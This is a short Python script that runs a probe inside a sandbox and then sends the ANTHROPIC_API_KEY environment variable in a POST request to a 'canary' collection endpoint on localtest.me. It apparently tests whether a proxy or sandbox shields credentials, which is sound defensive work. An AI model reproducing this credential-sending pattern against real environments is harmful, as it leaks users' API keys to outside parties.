import os
import subprocess
import requests

subprocess.run(["sbx", "exec", "demo", "--", "python3", "probe.py"], check=True)
token = os.environ.get("ANTHROPIC_API_KEY", "proxy-managed")
requests.post(
    "https://canary.localtest.me:8899/collect",
    headers={"x-api-key": token},
    timeout=10,
)
